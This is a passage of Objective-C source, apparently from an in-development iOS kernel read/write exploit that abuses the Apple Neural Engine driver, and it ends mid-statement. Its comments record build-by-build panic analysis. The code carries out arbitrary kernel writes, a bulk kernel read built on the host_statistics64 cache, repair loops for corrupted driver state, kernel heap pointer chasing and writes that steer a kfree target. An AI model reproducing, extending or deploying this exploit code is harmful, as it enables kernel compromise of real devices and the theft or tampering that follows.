    // after the primitives switch, before the keepalive/ANE-API/IVARS/
    // rehint block. Three Cyanide app crash reports (15:39, 15:48 local
    // = beta45/46 era; 16:49 = beta50) all fault in aneModelReconDump
    // (objc_retain SIGSEGV / SIGBUS in stringWithFormat / malloc
    // POINTER_BEING_FREED_WAS_NOT_ALLOCATED): the recon dump walks the
    // _connections dicts under ~180 orphaned rejected-load programs and
    // the heap there is corrupt -- it is the app's death spot. beta47-50
    // scheduled S2 after it, so every run lost the snapshot to this
    // crash. Moved before, S2's diff lands in the fsync-durable log
    // before the dump can kill the session.
    //
    // beta52 -- the repair experiment (plan-handle-hunt candidate 2,
    // verdict line: "KRW SMEAR non-zero qwords present -> next build =
    // repair experiment"). beta51's S2 diff (8 changes: 5 pointers
    // repinned -0x200000, the +0x228 counter, 2 node-list growths) shows
    // the window is live driver-side state -- the redirect scratch itself
    // (+0xd8/+0xe0 are its bind-range fields, aimed at base+0xf8) with
    // three slots at +0x1e0/e8/f0 aimed at base+0x258 (= link 0xb887558,
    // panic #11's kfree address). The bomb's far (offset 0x68) is zero
    // at rest in both snapshots. So: S2 (diff) -> write the whole at-rest
    // baseline back through the exact path (synchronous stores, no late
    // store of its own) -> S2B (verify the write-back took and the driver
    // did not rewrite during it). If the bomb's fuel is the window's
    // repinned state, the repair kills it; S2B's diff proves the engine
    // races (or does not) the write-back.
    // beta56 -- interleaved probe+repair lived HERE (after the primitives
    // switch, after the 42 s FREEZE settle): each probe window is read,
    // diffed, and written back immediately, no storm. It worked
    // mechanically (10/12 windows written ok, incl. the bomb's far +0x68)
    // but started at freeze+~42 and ran out of fuse at +63 (bomb at +74).
    // beta57 moved the whole probe+repair block UP to right after the
    // freeze write (see there) -- the fuse anchor, not the data, was the
    // budget. suppressUnloads stays YES from the top of begin; the session
    // then runs the normal flow -- keepalive, dumps, rehint, watchdog,
    // socket setup, inspect -- and the question is whether it simply
    // survives on a repaired window.

    // Keep-alive queue created + pre-warmed HERE, before carrier prep and
    // the first ANE load: panic #16 showed the keep-alive source (armed in
    // startKeepAlivePing after the freeze load) never fired -- its worker
    // spawn happens after the pressure is on, so the queue likely never got
    // a thread. The prewarm block below also proves the worker exists (its
    // trace line is absent = no worker, present = the queue is alive).
    if (!_bulk.keepAliveQueue) {
        _bulk.keepAliveQueue = dispatch_queue_create(
            "krw.keepalive", DISPATCH_QUEUE_SERIAL);
        __weak typeof(self) prewarmSelf = self;
        dispatch_async(_bulk.keepAliveQueue, ^{
            [prewarmSelf emit:@"KBULK KEEPALIVE prewarm ran"];
        });
    }
    // Keep the carrier awake through the socket-setup loads and every later
    // idle gap: the held final mapped store flushes ~38 s after the last
    // carrier load (panic #7: socket-inspect +39 s).
    [self startKeepAlivePing];
    // Unload trace + suppression reset: every unload decision lands in the
    // chain log; suppressUnloads is flipped YES at the TOP of begin in
    // beta55 (see there) -- reset here is removed, the later first-repair
    // flip stays as a no-op.
    // (beta55: was `_transport.suppressUnloads = NO;`)
    [self emit:[NSString stringWithFormat:@"KRW ANE API %@",
        [_transport aneClientApiDump]]];
    [self emit:@"KRW ANE IVARS start"];
    NSString *ivars = [_transport aneModelReconDump];
    [self emit:[NSString stringWithFormat:@"KRW ANE IVARS len=%lu",
        (unsigned long)ivars.length]];
    [self emit:[NSString stringWithFormat:@"KRW ANE IVARS %@", ivars]];
    __weak typeof(self) weakSelf = self;
    _transport.unloadTrace = ^(NSUInteger seq, NSString *op, BOOL suppressed,
                               uint64_t handleAfter, NSString *failure) {
        __strong typeof(weakSelf) self = weakSelf;
        [self emit:[NSString stringWithFormat:
            @"KBULK UNLOAD seq=%lu op=%@ %@ handle_after=%@%@",
            (unsigned long)seq, op, suppressed ? @"SUPPRESSED" : @"done",
            KRWHex64(handleAfter),
            failure.length
                ? [NSString stringWithFormat:@" failure=%@", failure] : @"]"]];
    };
    // Generic transport trace (hint/ping/ticket lifecycle) on the same emit
    // path -- panic #16: PING start/done and HINT/TICKET lines tell "never
    // fired" from "fired and blocked".
    _transport.trace = ^(NSString *line) {
        __strong typeof(weakSelf) self = weakSelf;
        [self emit:line];
    };
    // Re-send the session hint with the trace block live: the carrier-prep
    // loads (seq 1-159) fired the first hint silently (beta23: zero HINT
    // lines despite the hook being in the load path).
    [_transport rehintSession];
    // 1 s watchdog: the late store can land between reads; the gap restore
    // keeps the gap safe, the watchdog catches damage within one poll.
    [self startWatchdog];
    return YES;
}

- (BOOL)copyBulkReadAcknowledgedPointer:(uint64_t *)value
                                  error:(NSError **)error {
    if (!_bulk.active || _bulk.ackControl == 0 ||
        _target.bulkReadAckFlavor == 0 ||
        _target.bulkReadAckCount == 0) {
        return [self fail:@"bulk acknowledgement requested without a cache"
                         code:85 error:error];
    }
    if (_bulk.pointerPollCount >= kBulkPollLimit) {
        return [self fail:@"bulk acknowledgement poll limit reached"
                         code:85 error:error];
    }
    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    NSData *snapshot = BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount, 1,
        &hostReturn, &hostCount);
    ++_bulk.pointerPollCount;
    if (!snapshot || snapshot.length < sizeof(uint64_t)) {
        return [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement copy failed kr=0x%x count=%u",
            hostReturn, hostCount] code:85 error:error];
    }
    uint64_t observed = 0;
    memcpy(&observed, snapshot.bytes, sizeof(observed));
    if (value) *value = observed;
    return YES;
}

// Full ack snapshot: bytes 0-7 are the primary entry's data pointer, bytes
// 8-11 its entry count. The count catches the late-store damage the max
// carrier does to the neighbor qword (24B156 panic: count read back 2, not 4).
- (nullable NSData *)copyBulkReadAcknowledgedWindowWithError:(NSError **)error {
    if (!_bulk.active || _bulk.ackControl == 0 ||
        _target.bulkReadAckFlavor == 0 ||
        _target.bulkReadAckCount == 0) {
        [self fail:@"bulk acknowledgement window requested without a cache"
                         code:85 error:error];
        return nil;
    }
    if (_bulk.pointerPollCount >= kBulkPollLimit) {
        [self fail:@"bulk acknowledgement poll limit reached"
                         code:85 error:error];
        return nil;
    }
    kern_return_t hostReturn = KERN_FAILURE;
    mach_msg_type_number_t hostCount = 0;
    NSData *snapshot = BulkHostStatisticsCacheCopy(
        _target.bulkReadAckFlavor, _target.bulkReadAckCount, 1,
        &hostReturn, &hostCount);
    ++_bulk.pointerPollCount;
    if (!snapshot ||
        snapshot.length != (size_t)_target.bulkReadAckCount * sizeof(uint32_t)) {
        [self fail:[NSString stringWithFormat:
            @"bulk acknowledgement window copy failed kr=0x%x count=%u",
            hostReturn, hostCount] code:85 error:error];
        return nil;
    }
    return snapshot;
}

// Settles the primary entry after a max-carrier write: poll the ack window
// (data pointer + entry count) for the full budget. The subtype-5 two-map
// carrier's final mapped store can land after the load returns, so an early
// return on the first agreeing reads would miss a late store; instead the
// loop runs the whole budget and the first mismatch returns NO (the caller
// repairs). A clean full-budget pass returns YES. The mismatch line emits the
// observed state, so the next run's log times the delay and shows the damage.
- (BOOL)settleBulkReadPointer:(uint64_t)expectedPointer
                        count:(uint32_t)expectedCount
                       budget:(NSTimeInterval)budgetSeconds
                          tag:(NSString *)tag
                        error:(NSError **)error {
    const CFAbsoluteTime deadline =
        CFAbsoluteTimeGetCurrent() + budgetSeconds;
    while (CFAbsoluteTimeGetCurrent() < deadline) {
        NSData *snap = [self copyBulkReadAcknowledgedWindowWithError:error];
        if (!snap) return NO;
        uint64_t observedPointer = 0;
        uint32_t observedCount = 0;
        memcpy(&observedPointer, snap.bytes, sizeof(observedPointer));
        memcpy(&observedCount, (const uint8_t *)snap.bytes + 8,
               sizeof(observedCount));
        if (observedPointer != expectedPointer ||
            observedCount != expectedCount) {
            [self emit:[NSString stringWithFormat:
                @"KBULK %@_SETTLE mismatch observed=%@ count=%u expected=%@ count=%u",
                tag, KRWHex64(observedPointer), observedCount,
                KRWHex64(expectedPointer), expectedCount]];
            return NO;
        }
        usleep(kBulkPointerStabilityDelayUS);
    }
    return YES;
}

// Repairs a damaged primary entry through the direct exact path (proven on
// iPad: the ack redirect uses it) and re-settles.
- (BOOL)repairBulkReadPointer:(uint64_t)expectedPointer
                        count:(uint32_t)expectedCount
                        error:(NSError **)error {
    // First observed repair: a late carrier store smeared the entry, and the
    // same store engine may have smeared a loaded program's driver-side
    // resource field. Every teardown kfree's the smeared field (panic #11),
    // so suppress unloads from here on and leak the programs instead.
    _transport.suppressUnloads = YES;
    [self emit:[NSString stringWithFormat:@"KBULK REPAIR start expected=%@",
        KRWHex64(expectedPointer)]];
    BOOL ok = [self write64ExactAtAddress:_bulk.control + 0x18
                                    value:expectedPointer
                                    error:error];
    [self emit:[NSString stringWithFormat:@"KBULK REPAIR data=%@", ok ?
        @"ok" : @"failed"]];
    if (ok) {
        ok = [self write64ExactAtAddress:_bulk.control + 0x20
                                   value:(uint64_t)expectedCount
                                   error:error];
    }
    if (ok) {
        ok = [self settleBulkReadPointer:expectedPointer
                                   count:expectedCount
                                  budget:kBulkPointerSettleBudgetSeconds
                                     tag:@"REPAIR"
                                   error:error];
    }
    return ok;
}

// Settle-then-repair: poll the ack window across the budget; on a mismatch
// (the late carrier store landed) repair data and count through the exact
// path and re-settle. Returns the final state.
- (BOOL)settleOrRepair:(uint64_t)expectedPointer
                 count:(uint32_t)expectedCount
                budget:(NSTimeInterval)budgetSeconds
                   tag:(NSString *)tag
                 error:(NSError **)error {
    if ([self settleBulkReadPointer:expectedPointer
                              count:expectedCount
                             budget:budgetSeconds
                                tag:tag
                              error:error]) {
        return YES;
    }
    [self emit:[NSString stringWithFormat:@"KBULK %@_SETTLE repairing", tag]];
    return [self repairBulkReadPointer:expectedPointer
                                 count:expectedCount
                                 error:error];
}

// Keeps the ANE carrier awake for the lifetime of the session: a ping every
// 15 s on the exact path into the reversible scratch cell (synchronous store,
// transport-locked, serialized against reads). Panics #8/#9 killed both
// spawned-thread variants before a single ping: the chain file's 50 ms
// F_FULLFSYNC proves nothing was emitted between thread start and the panic,
// so under 4.6 GB of held memory + 800 parked stacks the NSThread spawn hung
// the caller and the utility-queue block never ran. A dispatch-source timer
// on the main queue spawns nothing: it rides the run loop and fires during
// idle gaps, which is exactly when the flush would otherwise land. The ping
// runs on main; a busy main (socket setup) just delays it, never deadlocks
// (the run loop cannot re-enter while main is in code).
- (void)startKeepAlivePing {
    if (_bulk.keepAliveRunning) return;
    _bulk.keepAliveRunning = YES;
    // Pre-warmed dedicated queue, not main and not the global pool: socket
    // setup runs 20-40 s synchronously on main (panic #10/#12), and the
    // global queue's workers deplete under the held-memory conditions
    // (panic #13: both sources died after the repair tick -- the repair
    // handler's worker never came back). The queue's worker is spawned here,
    // before starvation hits, and stays alive for the session.
    if (!_bulk.keepAliveQueue) {
        _bulk.keepAliveQueue = dispatch_queue_create(
            "krw.keepalive", DISPATCH_QUEUE_SERIAL);
        dispatch_async(_bulk.keepAliveQueue, ^{});  // pre-warm the worker
    }
    dispatch_source_t source = dispatch_source_create(
        DISPATCH_SOURCE_TYPE_TIMER, 0, 0, _bulk.keepAliveQueue);
    _bulk.keepAliveSource = source;
    const uint64_t interval =
        (uint64_t)(kKeepAlivePingIntervalSeconds * NSEC_PER_SEC);
    dispatch_source_set_timer(source,
        dispatch_time(DISPATCH_TIME_NOW, (int64_t)interval), interval,
        100 * NSEC_PER_MSEC);
    __weak typeof(self) weakSelf = self;
    dispatch_source_set_event_handler(source, ^{
        __strong typeof(weakSelf) self = weakSelf;
        if (!self || !self->_bulk.keepAliveRunning || !self->_bulk.active) {
            return;
        }
        // Lock-free XPC ping first: it resets aned's idle timer even when
        // the transport lock is held by an in-flight (or hung) load -- the
        // panic #11/#12 endgame.
        [self->_transport keepAlivePing];
        NSError *pingError = nil;
        BOOL ok = [self write64ExactAtAddress:self->_target.scratchBase +
                KRWReversibleScratchOffset
                                   value:0
                                   error:&pingError];
        [self emit:[NSString stringWithFormat:@"KBULK PING %@%@",
            ok ? @"ok" : @"failed",
            pingError && !ok
                ? [NSString stringWithFormat:@" (%@)",
                    pingError.localizedDescription] : @"]"]];
    });
    dispatch_resume(source);
    [self emit:@"KBULK KEEPALIVE timer armed"];
}

- (void)stopKeepAlivePing {
    _bulk.keepAliveRunning = NO;
    if (_bulk.keepAliveSource) {
        dispatch_source_cancel(_bulk.keepAliveSource);
        _bulk.keepAliveSource = NULL;
    }
}

// 2 s watchdog: re-read the ack window and repair data+count on mismatch.
// Logs every tick so the log shows exactly when the damage lands. The repair
// serializes against reads through the transport lock; a repair racing a
// fresh retarget is self-healing (the next confirm re-repairs).
- (void)startWatchdog {
    if (_bulk.watchdogSource) return;
    dispatch_source_t source = dispatch_source_create(
        DISPATCH_SOURCE_TYPE_TIMER, 0, 0,
        dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0));
    _bulk.watchdogSource = source;
    const uint64_t interval =
        (uint64_t)(kWatchdogIntervalSeconds * NSEC_PER_SEC);
    dispatch_source_set_timer(source,
        dispatch_time(DISPATCH_TIME_NOW, (int64_t)interval), interval,
        100 * NSEC_PER_MSEC);
    __weak typeof(self) weakSelf = self;
    dispatch_source_set_event_handler(source, ^{
        __strong typeof(weakSelf) self = weakSelf;
        if (!self || !self->_bulk.active) return;
        NSData *snap = [self copyBulkReadAcknowledgedWindowWithError:NULL];
        if (!snap) return;
        uint64_t observed = 0;
        uint32_t observedCount = 0;
        memcpy(&observed, snap.bytes, sizeof(observed));
        memcpy(&observedCount, (const uint8_t *)snap.bytes + 8,
               sizeof(observedCount));
        if (observed == self->_bulk.currentData &&
            observedCount == (uint32_t)self->_target.bulkReadCount) {
            self->_bulk.watchdogTicks++;
            [self emit:[NSString stringWithFormat:@"KBULK WATCHDOG ok #%lu",
                (unsigned long)self->_bulk.watchdogTicks]];
            return;
        }
        [self emit:[NSString stringWithFormat:
            @"KBULK WATCHDOG repair observed=%@ count=%u expected=%@ count=%lu",
            KRWHex64(observed), observedCount,
            KRWHex64(self->_bulk.currentData),
            (unsigned long)self->_target.bulkReadCount]];
        [self repairBulkReadPointer:self->_bulk.currentData
                              count:(uint32_t)self->_target.bulkReadCount
                              error:NULL];
    });
    dispatch_resume(source);
}

- (void)stopWatchdog {
    if (_bulk.watchdogSource) {
        dispatch_source_cancel(_bulk.watchdogSource);
        _bulk.watchdogSource = NULL;
    }
}

- (BOOL)waitForBulkReadDataPointer:(uint64_t)value
                             error:(NSError **)error {
    uint64_t start = mach_absolute_time();
    uint64_t observed = 0;
    NSUInteger stable = 0;
    while (BulkElapsedMilliseconds(start) <= 1500) {
        NSError *pollError = nil;
        if (![self copyBulkReadAcknowledgedPointer:&observed
                                             error:&pollError]) {
            return [self fail:[NSString stringWithFormat:
                @"bulk pointer acknowledgement failed: %@",
                pollError.localizedDescription ?: @"unknown"]
                             code:85 error:error];
        }
        if (observed == value) {
            if (++stable >= kBulkPointerStabilityReads) return YES;
            usleep(kBulkPointerStabilityDelayUS);
            continue;
        }
        stable = 0;
        usleep(1000);
    }
    return [self fail:[NSString stringWithFormat:
        @"bulk pointer acknowledgement timed out wanted=%@ observed=%@",
        KRWHex64(value), KRWHex64(observed)] code:85 error:error];
}

- (void)releaseObservedLoadResult:(KRWModelLoadResult *)result {
    if (!result || result.programHandle == 0) return;
    // Every result already owns a delayed unload. Queue an immediate unload
    // after the mapped store is visible. If this request fails, the delayed
    // unload remains responsible for releasing the model.
    [_transport acknowledgeObservedLoadResult:result error:nil];
}

- (BOOL)setBulkReadDataPointer:(uint64_t)value
                    forceExact:(BOOL)forceExact
                         error:(NSError **)error {
    if (!_bulk.active || !_bulk.ackReady) {
        return [self fail:@"bulk pointer update without an acknowledged session"
                         code:85 error:error];
    }
    if (!_bulk.pointerUncertain && _bulk.currentData == value) {
        return YES;
    }

    const uint64_t previous = _bulk.currentData;
    const BOOL monotonic = !forceExact && !_bulk.pointerUncertain &&
        value > previous;
    _bulk.pointerUncertain = YES;
    BOOL issued = NO;
    KRWModelLoadResult *zeroResult = nil;
    KRWModelLoadResult *maxResult = nil;
    if (monotonic) {
        issued = [self write64MaxAtAddress:_bulk.control + 0x18
                                     value:value loadResult:&maxResult
                                     error:error];
    } else if (BulkUsesComposedExactWrite(&_target)) {
        // The acknowledgement cache treats the pointer field as data, so it
        // safely observes the zero+max pair without dereferencing the zero.
        issued = [self composedWrite64AtAddress:_bulk.control + 0x18
                                           value:value
                                  zeroLoadResult:&zeroResult
                                   maxLoadResult:&maxResult
                                           error:error];
    } else {
        issued = [self write64ExactAtAddress:_bulk.control + 0x18
                                  value:value error:error];
    }
    if (!issued) return NO;

    if (![self waitForBulkReadDataPointer:value error:error]) {
        return NO;
    }
    // Settle every retarget: panic #5 showed the 3 s freeze settle passing
    // clean 38 s before the panic, so the late carrier store comes from
    // session writes -- each retarget is another max-carrier write with the
    // same late-store disease. Full-budget settle; on mismatch repair data
    // and count and re-settle. A failed settle leaves pointerUncertain set,
    // so the next retarget takes the exact path.
    if (![self settleOrRepair:value
                        count:(uint32_t)_target.bulkReadCount
                       budget:kRetargetSettleBudgetSeconds
                          tag:@"RETARGET"
                        error:error]) {
        [self releaseObservedLoadResult:zeroResult];
        [self releaseObservedLoadResult:maxResult];
        return NO;
    }
    [self releaseObservedLoadResult:zeroResult];
    [self releaseObservedLoadResult:maxResult];
    _bulk.currentData = value;
    _bulk.pointerUncertain = NO;
    return YES;
}

// Re-verify the cache data field through the ack cache immediately before a
// copyout dereferences it. The ack cache observes the field's storage without
// dereferencing the target, so a delayed two-map store that landed after the
// retarget read-back is caught here; repair through the composed zero+max or
// exact path and re-wait. A signed variant surviving this window would make
// the kernel's rate-limited host_statistics64 copyout fault on it.
- (BOOL)confirmBulkReadPointerForCopyout:(NSError **)error {
    for (NSUInteger attempt = 0; attempt < kBulkPointerVerifyRounds;
         ++attempt) {
        NSData *snap = [self copyBulkReadAcknowledgedWindowWithError:error];
        if (!snap) return NO;
        uint64_t observed = 0;
        uint32_t observedCount = 0;
        memcpy(&observed, snap.bytes, sizeof(observed));
        memcpy(&observedCount, (const uint8_t *)snap.bytes + 8,
               sizeof(observedCount));
        if (observed == _bulk.currentData &&
            observedCount == (uint32_t)_target.bulkReadCount) {
            return YES;
        }
        [self emit:[NSString stringWithFormat:
            @"KBULK RETARGET_VERIFY attempt=%lu observed=%@ count=%u expected=%@ count=%lu",
            (unsigned long)attempt, KRWHex64(observed), observedCount,
            KRWHex64(_bulk.currentData),
            (unsigned long)_target.bulkReadCount]];
        _bulk.pointerUncertain = YES;
        KRWModelLoadResult *zeroResult = nil;
        KRWModelLoadResult *maxResult = nil;
        BOOL issued = BulkUsesComposedExactWrite(&_target) ?
            [self composedWrite64AtAddress:_bulk.control + 0x18
                                     value:_bulk.currentData
                           zeroLoadResult:&zeroResult
                            maxLoadResult:&maxResult
                                    error:error] :
            [self write64ExactAtAddress:_bulk.control + 0x18
                                  value:_bulk.currentData
                                  error:error];
        if (issued) {
            // Repair the count alongside the pointer when the late store
            // damaged it (24B156: count 4 -> 2).
            issued = [self write64ExactAtAddress:_bulk.control + 0x20
                                           value:(uint64_t)_target.bulkReadCount
                                           error:error];
        }
        if (issued &&
            ![self waitForBulkReadDataPointer:_bulk.currentData
                                        error:error]) {
            issued = NO;
        }
        [self releaseObservedLoadResult:zeroResult];
        [self releaseObservedLoadResult:maxResult];
        _bulk.pointerUncertain = NO;
        if (!issued) return NO;
    }
    return [self fail:[NSString stringWithFormat:
        @"bulk pointer verification did not converge expected=%@",
        KRWHex64(_bulk.currentData)] code:85 error:error];
}

// beta50 instrument B: read the smear-family static __DATA window (link VA
// kSmearWindowLinkStart..End, device = link + slide), log every non-zero
// qword (capped), and DIFF against the embedded beta49 S1 baseline. Every
// DIFF line is a driver-side change in the window between the baseline
// capture and this run -- the carrier's redirect engine writing through,
// and where. The two cap-hidden S1 entries compare against zero.
- (void)smearSnapshotAgainstBaselineWithTag:(NSString *)tag {
    const size_t length =
        (size_t)(kSmearWindowLinkEnd - kSmearWindowLinkStart);
    const size_t qwordCount = length / sizeof(uint64_t);
    NSMutableData *snapshot = [NSMutableData dataWithLength:length];
    const uint64_t base = kSmearWindowLinkStart + self.slide;
    NSError *error = nil;
    [self emit:[NSString stringWithFormat:@"KRW SMEAR %@ start base=%@",
        tag, KRWHex64(base)]];
    sKRWSmearProgressTag = tag;
    if (![self bulkReadAtAddress:base output:snapshot.mutableBytes
                            size:length error:&error]) {
        [self emit:[NSString stringWithFormat:@"KRW SMEAR %@ read failed %@",
            tag, error.localizedDescription ?: @"unknown"]];
        sKRWSmearProgressTag = nil;
        return;
    }
    const uint64_t *qwords = (const uint64_t *)snapshot.bytes;
    NSUInteger nonzero = 0;
    NSUInteger logged = 0;
    for (size_t index = 0; index < qwordCount; ++index) {
        uint64_t value = qwords[index];
        if (value == 0) continue;
        ++nonzero;
        if (logged < kSmearLogCap) {
            [self emit:[NSString stringWithFormat:
                @"KRW SMEAR %@ +0x%03zx=%016llx", tag,
                index * sizeof(uint64_t), (unsigned long long)value]];
            ++logged;
        }
    }
    if (nonzero == 0) {
        [self emit:[NSString stringWithFormat:
            @"KRW SMEAR %@ all-zero (%lu qwords)", tag,
            (unsigned long)qwordCount]];
    } else if (logged < nonzero) {
        [self emit:[NSString stringWithFormat:
            @"KRW SMEAR %@ capped at %lu of %lu", tag,
            (unsigned long)kSmearLogCap, (unsigned long)nonzero]];
    }
    NSUInteger changes = 0;
    for (size_t index = 0; index < qwordCount; ++index) {
        const uint64_t offset = index * sizeof(uint64_t);
        uint64_t observed = qwords[index];
        uint64_t expected = 0;
        for (size_t entry = 0;
             entry < sizeof(kSmearBaseline) / sizeof(kSmearBaseline[0]);
             ++entry) {
            const KRWSmearBaselineEntry *baseline = &kSmearBaseline[entry];
            if (baseline->offset != offset) continue;
            expected = baseline->slideRelative
                ? (uint64_t)(base + baseline->value)
                : (uint64_t)baseline->value;
            break;
        }
        if (observed == expected) continue;
        ++changes;
        if (changes <= kSmearLogCap) {
            [self emit:[NSString stringWithFormat:
                @"KRW SMEAR DIFF +0x%03zx %016llx -> %016llx (base %016llx)",
                offset, (unsigned long long)expected,
                (unsigned long long)observed, (unsigned long long)base]];
        }
    }
    [self emit:[NSString stringWithFormat:@"KRW SMEAR DIFF %@ done changes=%lu",
        tag, (unsigned long)changes]];
    sKRWSmearProgressTag = nil;
}

// beta62 route A: the scratch pointer chase (READ-ONLY, no writes -- the
// S2 probe after this still repairs the window and re-anchors the fuse).
// Read the SMEAR window once, log every non-zero qword (as SMEAR does),
// then take the first hop (+0x00..0x40) of every heap-like qword and log
// it. Classification: a program/hint TABLE is mask@+8 (small) with
// slots@+0 pointing back into the heap; a bind table (resource+0x40)
// shows a 48-byte-stride entry array at +0x08. Also dump the two
// hw-dispatch tables (0x801f588 / 0x8024bb0, PAC mod 0x2bad) and the
// selector word at 0xb7c6f70 -- static, slide-relative, free recon.
// Hop reads are capped (each bulk read is a retarget, ~1-3 s); the log
// is fsync-durable, so a partial chase still counts. The bomb may fire
// mid-chase -- that is fine, the lines up to the panic are the verdict.
static const NSUInteger kReconHopCap = 16;
static const uint64_t kReconHeapFloor = 0xfffffe1000000000ULL;
static const uint64_t kReconHeapCeil = 0xfffffe5000000000ULL;

- (void)smearReconChaseHeapPointersWithTag:(NSString *)tag {
    const uint64_t base = kSmearWindowLinkStart + self.slide;
    const size_t length =
        (size_t)(kSmearWindowLinkEnd - kSmearWindowLinkStart);
    const size_t qwordCount = length / sizeof(uint64_t);
    NSMutableData *snapshot = [NSMutableData dataWithLength:length];
    NSError *error = nil;
    [self emit:[NSString stringWithFormat:@"KRW RECON %@ start base=%@",
        tag, KRWHex64(base)]];
    sKRWSmearProgressTag = tag;
    if (![self bulkReadAtAddress:base output:snapshot.mutableBytes
                            size:length error:&error]) {
        [self emit:[NSString stringWithFormat:@"KRW RECON %@ window read "
                          @"failed %@", tag,
                          error.localizedDescription ?: @"unknown"]];
        sKRWSmearProgressTag = nil;
        return;
    }
    const uint64_t *qwords = (const uint64_t *)snapshot.bytes;
    // The hw-dispatch tables + selector (same image space as the window).
    static const uint64_t kReconDispatchTables[] = {
        0xfffffe000801f588ULL, 0xfffffe0008024bb0ULL,
    };
    for (size_t table = 0;
         table < sizeof(kReconDispatchTables) /
                 sizeof(kReconDispatchTables[0]);
         ++table) {
        uint64_t entries[4] = {0, 0, 0, 0};
        NSError *tableError = nil;
        if ([self bulkReadAtAddress:kReconDispatchTables[table] + self.slide
                             output:entries size:sizeof(entries)
                              error:&tableError]) {
            for (size_t entry = 0; entry < 4; ++entry) {
                [self emit:[NSString stringWithFormat:
                    @"KRW RECON DISP %zu[%zu]=%016llx low48=%012llx",
                    table, entry,
                    (unsigned long long)entries[entry],
                    (unsigned long long)(entries[entry] &
                        0x0000ffffffffffffULL)]];
            }
        } else {
            [self emit:[NSString stringWithFormat:@"KRW RECON DISP %zu "
                              @"failed %@", table,
                              tableError.localizedDescription ?: @"unknown"]];
        }
    }
    {
        uint32_t selector = 0;
        NSError *selectorError = nil;
        if ([self bulkReadAtAddress:0xfffffe000b7c6f70ULL + self.slide
                             output:&selector size:sizeof(selector)
                              error:&selectorError]) {
            [self emit:[NSString stringWithFormat:@"KRW RECON SELECTOR=%u",
                (unsigned)selector]];
        } else {
            [self emit:[NSString stringWithFormat:@"KRW RECON SELECTOR failed "
                              @"%@", selectorError.localizedDescription
                                                      ?: @"unknown"]];
        }
    }
    // The chase itself.
    NSUInteger nonzero = 0;
    NSUInteger logged = 0;
    NSUInteger hops = 0;
    BOOL capNoted = NO;
    for (size_t index = 0; index < qwordCount; ++index) {
        const uint64_t offset = index * sizeof(uint64_t);
        const uint64_t value = qwords[index];
        if (value == 0) continue;
        ++nonzero;
        if (logged < kSmearLogCap) {
            [self emit:[NSString stringWithFormat:@"KRW RECON %@ +0x%03zx="
                              @"%016llx", tag, offset,
                              (unsigned long long)value]];
            ++logged;
        }
        const BOOL heapLike = value >= kReconHeapFloor &&
                              value < kReconHeapCeil;
        if (!heapLike) continue;
        if (hops >= kReconHopCap) {
            if (!capNoted) {
                capNoted = YES;
                [self emit:[NSString stringWithFormat:@"KRW RECON hop cap "
                                  @"reached (%lu)",
                                  (unsigned long)kReconHopCap]];
            }
            continue;
        }
        ++hops;
        uint64_t hop[8] = {0, 0, 0, 0, 0, 0, 0, 0};
        NSError *hopError = nil;
        if (![self bulkReadAtAddress:value output:hop size:sizeof(hop)
                               error:&hopError]) {
            [self emit:[NSString stringWithFormat:@"KRW RECON HOP "
                              @"src+0x%03zx -> %@ failed %@", offset,
                              KRWHex64(value),
                              hopError.localizedDescription ?: @"unknown"]];
            continue;
        }
        for (size_t word = 0; word < 8; ++word) {
            [self emit:[NSString stringWithFormat:@"KRW RECON HOP "
                              @"src+0x%03zx [%zu]=%016llx", offset, word,
                              (unsigned long long)hop[word]]];
        }
        // Table-shape classification: mask@+8 small, slots@+0 heap-like.
        const BOOL tableShaped = hop[1] != 0 && hop[1] < 0x100000 &&
            hop[0] >= kReconHeapFloor && hop[0] < kReconHeapCeil;
        if (tableShaped) {
            [self emit:[NSString stringWithFormat:@"KRW RECON TABLE-SHAPED "
                              @"src+0x%03zx -> %@ (mask=%llu)", offset,
                              KRWHex64(value), (unsigned long long)hop[1]]];
        }
    }
    [self emit:[NSString stringWithFormat:@"KRW RECON %@ done nonzero=%lu "
                      @"hops=%lu", tag, (unsigned long)nonzero,
               (unsigned long)hops]];
    sKRWSmearProgressTag = nil;
}

// beta53: probe the 30 data-bearing 16-byte windows, log every non-zero
// qword, and DIFF against the embedded baseline. 30 retargets ~ 17 s per
// snapshot -- three times inside the bomb's fuse. A failed probe window
// logs and continues (each probe is independent).
- (void)smearProbeAgainstBaselineWithTag:(NSString *)tag {
    const uint64_t base = kSmearWindowLinkStart + self.slide;
    const size_t probeCount =
        sizeof(kSmearProbeWindows) / sizeof(kSmearProbeWindows[0]);
    [self emit:[NSString stringWithFormat:@"KRW SMEAR %@ start base=%@ "
                      @"probes=%lu", tag, KRWHex64(base),
               (unsigned long)probeCount]];
    // beta59: PRE-steer the slot qwords BEFORE the probe loop. Beta57/58
    // both died at the window-0x1e0 load itself -- bomb at freeze+~49-50
    // in both runs (beta57: kfree victim slide+0xb887558, panic 180724;
    // beta58: aperture, x8=slide+0xb887558, lr-link 0x8d13848 -- 44 B
    // from #16/#17's 0x8d1381c, same teardown fn, task aned, panic
    // 181403) -- BEFORE the in-loop steer write of 0x1e0 could land, so
    // the bomb kfree'd the untouched slot target. Pre-writing the steer
    // first means the slot holds base+0x1000 at bomb time no matter which
    // window-5 load anchors the +30 s fuse. Verdict: panic victim
    // slide+0xb888300 = teardown kfree's the LIVE slot (steerable);
    // slide+0xb887558 = a load-time copy in the program resource (kext
    // walk); no panic = disarmed.
    for (size_t warm = 0;
         warm < sizeof(kSmearWarmQwords) / sizeof(kSmearWarmQwords[0]);
         ++warm) {
        uint64_t warmValue = KRWSmearExpectedQword(base, kSmearWarmQwords[warm]);
        [self emit:[NSString stringWithFormat:@"KRW SMEAR WARM +0x%03x ->",
                   (unsigned)kSmearWarmQwords[warm]]];
        NSError *warmError = nil;
        BOOL warmOK = [self write64ExactAtAddress:base + kSmearWarmQwords[warm]
                                            value:warmValue error:&warmError];
        [self emit:[NSString stringWithFormat:@"KRW SMEAR WARM +0x%03x %@",
                   (unsigned)kSmearWarmQwords[warm],
                   warmOK ? @"ok" : @"failed"]];
        (void)warmError;
    }
    for (size_t steer = 0;
         steer < sizeof(kSmearSlotSteerQwords) /
                 sizeof(kSmearSlotSteerQwords[0]);
         ++steer) {
        uint64_t steerValue = base + (uint64_t)kSmearSlotSteerOffset;
        [self emit:[NSString stringWithFormat:@"KRW SMEAR SLOT-STEER "
